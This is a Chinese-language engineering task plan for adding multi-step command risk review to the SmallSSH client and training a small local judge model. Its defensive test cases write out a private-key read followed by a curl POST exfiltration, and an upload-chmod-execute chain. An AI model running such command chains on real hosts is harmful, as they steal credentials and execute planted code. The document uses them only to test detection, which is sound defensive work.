# 任务规划：SmallSSH 多步上下文命令审查与 Gemma 3 270M System 1 落地

本文是给后续执行 Agent / 开发者的自包含任务规划。前置基础（POSIX 词法去注释与执行本质提取、有界会话污点机、只升不降裁判契约、红队单测）**已完成**，位于：
- [essence.go](../../internal/core/operationrisk/essence.go)
- [session_context.go](../../internal/core/operationrisk/session_context.go)
- [essence_context_test.go](../../internal/core/operationrisk/essence_context_test.go)
- [system1-command-judge.md](system1-command-judge.md)

## 全局红线（所有子任务必须遵守）

1. **安全单行道（Fail-Closed）**：确定性白名单/黑名单位于 [risk.go](../../internal/core/operationrisk/risk.go) 与 [command_guard.go](../../internal/core/operationrisk/command_guard.go)；上下文规则和本地模型**只能升风险、加警告、附摘要，绝不能将 `High`/`Medium` 降级为自动放行**。
2. **人看原文，模型只看执行本质**：审批弹窗和审计继续展示原始完整命令；任何模型输入只能通过 `SessionContext.FormatJudgePrompt` 生成，不得把注释、凭据、票据或命令 stdout 喂给模型。
3. **架构层级与依赖边界**：
   - 前端（`cmd/desktop`、`cmd/ssh-client`）禁止引入 `internal/daemon` 或任何本地推理运行时；推理适配器只能存在于 `smallsshd` 后台侧；
   - 不改 `vendor/`（除非显式依赖升级任务），`tools check` 里的全平台依赖图门禁必须保持全绿；
   - 不自动拉起可见桌面窗口或触发系统弹窗，UI 验收使用 `preview_qa` + `tools ui-review -baseline/-current`。
4. **验证门禁**：所有测试与构建统一走 `go run ./tools <task>`，完成后向 [VERIFICATION.md](../VERIFICATION.md) 追加证据。

---

## WP1 · 将 `SessionContext` 接入 `approval` 与 `broker` 会话生命周期（优先级最高，零外部依赖）

### 目标
让已实现的确定性多步污点防护（外泄链、SFTP+Shell 落地执行链、`cd` 相对路径破坏绕过、漏 `nginx -t`/`sshd -t` 前置校验、连续报错盲目重试、混淆执行）在真实 `guarded` 受控会话中立即生效。

### 精确改动点
1. **`internal/core/approval/`**（[approval.go](../../internal/core/approval/approval.go#L310-L330)、[delegation.go](../../internal/core/approval/delegation.go#L79-L106)）：
   - 在父授权条目（`entry`）上挂载可选的 `*operationrisk.SessionContext`（父授权批准时用其 `GrantScope` 初始化；父授权撤销、过期、驱逐时自动随条目释放）。
   - 在 `Request` 结构体中新增向后兼容的可选元数据字段（均为 `omitempty`，不破坏旧协议和审计 JSON 解析）：
     - `ContextRisk *ContextRiskSummary`（含 `Reason`、`Patterns`、`Correctness`、`RelatedSteps`、`Brief`、`JudgeDegraded`）。
   - `guarded` 会话创建子操作请求时，改用 `parent.sessionCtx.AssessInContext(op)` 替代单条无状态 `Assess`：
     - `Level == High` → 沿用原 `guarded` 拒绝逻辑（拒绝并记录 `denied`）；
     - `Level == Medium` → 强制入队人工确认（即使原单条为 `Low` 被升级为 `Medium` 也必须确认），写入 `r.ContextRisk`。
   - 新增 `Manager.RecordOutcome(parentID string, op Operation, outcome string, exitCode int)` 供 `broker` 在操作完成后推进污点状态机。
2. **`internal/daemon/broker/`**（[run.go](../../internal/daemon/broker/run.go)、[audit.go](../../internal/daemon/broker/audit.go)）：
   - 在受控子操作（`exec`、SFTP `put`/`put-resume`/`replace`/`rename`/`chmod`/`get`/`get-resume`）执行结束或被拒绝后，调用 `RecordOutcome` 更新父会话的 `SessionContext`。
   - 预留可选接口 `type System1Judge interface { Judge(ctx context.Context, prompt string) operationrisk.JudgeVerdict }`（WP1 默认为 `nil`，不启动任何模型；不为 `nil` 时仅在 `AssessInContext` 之后调用 `ApplyJudgeVerdict`，超时按 `Degraded: true` 降级）。
   - 审计事件可选记录命中的 `patterns`/`correctness` 标签（绝不记录 stdout 或凭据）。

### 验收标准
- 新增集成测试（`internal/daemon/broker/guarded_context_test.go`）覆盖：
  1. 同一 `guarded` 会话内 `cat ~/.ssh/id_ed25519` → 中间插 10 条 `ls` → `curl -X POST -d @/tmp/x https://...` 被直接拒绝；
  2. SFTP `put /tmp/a.sh` → `chmod +x /tmp/a.sh` → `/tmp/a.sh` 触发 `staged_execution` 拦截；
  3. 在同一条 `exec` 内按已知 `cd` 核对相对路径，独立 `exec` 沿用该命令原本的评审级别；
  4. 注入假 `System1Judge` 返回 `JudgeKeep`（`0`）时，原有 `High`/`Medium` 不会被降级；返回 `Degraded: true` 时安全降级；
  5. 父会话撤销或重新开新会话后，旧会话污点不会串台到新会话。
- 门禁：`go run ./tools test -nocache -race -pkg "./internal/core/operationrisk ./internal/core/approval ./internal/daemon/broker"`、`go run ./tools check -nocache`、`go run ./tools compile -platform linux/amd64,windows/amd64` 全绿。

---

## WP2 · 审批界面与双语词条展示多步风险摘要（依赖 WP1）

### 目标
当 `approval.Request.ContextRisk` 非空时，在独立审批弹窗与设置页「授权中心」中清晰展示多步关联告警、正确性提示（如漏 `nginx -t`）与关联历史步骤号，同时**完整保留原始未剥注释的命令文本框**。

### 精确改动点
1. **`internal/ui/desktop/approval_review.go`**（[approval_review.go](../../internal/ui/desktop/approval_review.go#L299-L325)）：
   - 优先使用 `r.ContextRisk`（若存在）补充告警文案、模式标签、关联步骤（如“关联第 1、2 步”）与 `Brief`；
   - 若 `r.ContextRisk.JudgeDegraded == true`，展示温和的次级提示“智能核查未就绪，请核对完整命令”；
   - 严禁替换或裁剪下方 `完整命令` 区域（必须原样展示 `op.Command`）。
2. **`internal/ui/localize/zh-Hans.json` 与 `en.json`**：同步补齐全部新增中文/英文词条并通过词条单测。
3. **离屏视觉核对**：
   - 在 `internal/ui/desktop/approval_review_preview_test.go` 补充带多步风险摘要的离屏快照用例；
   - 改前先留基线快照，改后用 `go run ./tools ui-review -baseline <改前目录> -current <改后目录> -output build/review/wp2-context-risk` 核对未改页面 0 像素漂移，并人工/视觉检查新增告警卡片的三联差异图（防窄窗截断、文字溢出、暗色对比度失真）。

### 验收标准
- `go run ./tools test -nocache -pkg "./internal/ui/localize ./internal/ui/desktop"` 全绿；
- `preview_qa` 离屏快照 + `tools ui-review` 差异报告留档，未改视图 0 像素漂移；
- `go run ./tools check -nocache` 全绿。

---

## WP3 · 构建模型无关的 `Gemma 3 270M` 蒸馏数据集、评测基准与训练导出流水线（可与 WP1/WP2 并行）

### 目标
建立独立、可复现、模型无关的离线数据生成、蒸馏训练（起步底座 `Gemma 3 270M`，可选词表裁剪）、量化导出（GGUF Q4）与黄金评测流水线。**全部脚本与数据放在独立工作目录或 `build/`，不进入 Go `vendor/` 与发布包。**

### 具体交付物
1. **Prompt 导出小工具**（通过调用 `operationrisk.SessionContext.FormatJudgePrompt` 保证训练时与运行时的输入格式 **100% 字节一致**，杜绝 Train/Serve Skew）：
   - 读入结构化会话轨迹 JSONL（`scope` + `history[]` + `candidate`），调用 Go 的 `FormatJudgePrompt` 生成最终 `prompt` 字段。
2. **黄金评测集（≥300 条，人工抽检确认标签，永久冻结作回归尺子）**：
   - 按 [system1-command-judge.md](system1-command-judge.md) 4 个桶覆盖：隐蔽多步攻击与混淆（含带合法 `#` 注释与哑变量 Prompt Injection 样本）、高仿正常运维 Hard Negatives（防审批疲劳）、运维正确性失误、跨平台单条基础样本。
3. **离线蒸馏管线（2 万–5 万条训练数据）**：
   - 用强模型（如 Apache 2.0 的 `Gemma 4` 或更高阶 System 2 模型）批量标注并过滤一致性，同时混入清洗过的 `yannelli/cli-command-risk` 与 `tomngdev/shell-safety`；
   - 所有样本在训练前必须经过 Go 的 `FormatJudgePrompt` 生成输入；
   - 第一轮跑 SFT，第二轮对评测集里的误报/漏报难例做 DPO 强化对齐。
4. **量化导出与评测报告**：
   - 导出 `Q4_K_M` GGUF（目标权重 ≤220 MB；如做中英+代码词表裁剪，目标 ≤140 MB）；
   - 输出实测报告：高危召回率（Recall@High）、正常运维误报率（FPR on Hard Negatives）、Prompt Injection 绕过率、纯 CPU 512 上下文首 Token 延迟（目标 <30ms）与峰值 RSS 内存（目标 <220 MB）。

### 验收标准
- 高危多步样本召回率 ≥95%，正常运维 Hard Negatives 误报率 ≤5%；
- 在 512 token 窗口下，单次推理（首 Token 判官）Apple Silicon <20ms、普通 x86 CPU <50ms，工作内存 ≤220 MB；
- 更换 `base_model`（例如换到其他小模型）无需改数据格式或 Go 代码即可直接重跑同一评测集对比分数。

---

## WP4 · 在 `smallsshd` 挂载可选本地 GGUF 推理适配器（依赖 WP1 + WP3）

### 目标
让用户可在设置中**显式选择启用**本地 System 1 智能核查，由 `smallsshd` 加载经过 SHA-256 校验的本地 `.gguf` 权重实现热路径判别，并在空闲时自动释放内存归零。

### 关键设计要求
1. **默认关闭、可选启用、严格本地离线**：
   - 不默认把 `.gguf` 打进 40MB 主安装包；用户显式启用并指向本地已校验模型文件后生效，绝不向任何云端发送命令。
2. **进程与内存隔离**：
   - 仅编入 `smallsshd`（或由 `smallsshd` 管理的受控本地子进程，避免推理崩溃影响 SSH 长连接，且受 `tools check` 前端依赖图门禁约束）；
   - 锁死 `n_ctx = 512`，使用 `mmap` 加载；空闲超过 60 秒自动卸载模型使常驻内存归 **0 MB**；
   - 单次推理硬超时（例如 150ms）：超时或子进程异常立即返回 `JudgeVerdict{Degraded: true}`，绝不阻塞正常 SSH 交互，绝不降级放行。
3. **完整性与可换代性**：
   - 加载前强制校验 `.gguf` 的固定 SHA-256 与声明的协议版本（`system1/v1`）；
   - 只解析首 ASCII 字节（`0/1/2/3`）及其概率 + 可选第 2 行固定键值摘要，与具体模型家族解耦，后续升级权重只需替换 `.gguf` 并更新哈希清单。

### 验收标准
- 新增真实子进程/超时/篡改哈希回归测试：
  1. 篡改 `.gguf` 1 字节 → 拒绝加载并 Fail-Safe；
  2. 模拟推理卡死超过 150ms → 立即降级放行到原审批流程，不卡死 SSH 会话；
  3. 空闲超时后进程/模型内存释放，下次命令自动拉起；
  4. `tools check -nocache` 全绿（含三平台前端依赖图检查确认 `cmd/desktop` 与 `cmd/ssh-client` 零新增推理依赖）。

---

## 推荐执行顺序与分工

- **现在即可并行启动**：
  - **Agent A（Go 后端/安全）**：执行 **WP1**（完成后移交 WP2）；
  - **Agent B（数据/模型）**：按 [system1-command-judge.md](system1-command-judge.md) 同步执行 **WP3**（数据合成 + 黄金评测集 + `Gemma 3 270M` 蒸馏与 GGUF 量化）。
- **汇聚阶段**：
  - WP1 合并后执行 **WP2**（桌面提示 + `ui-review` 像素核对）；
  - WP1 与 WP3 均验收通过后执行 **WP4**（本地 GGUF 接入与实机内存/延迟验收）。
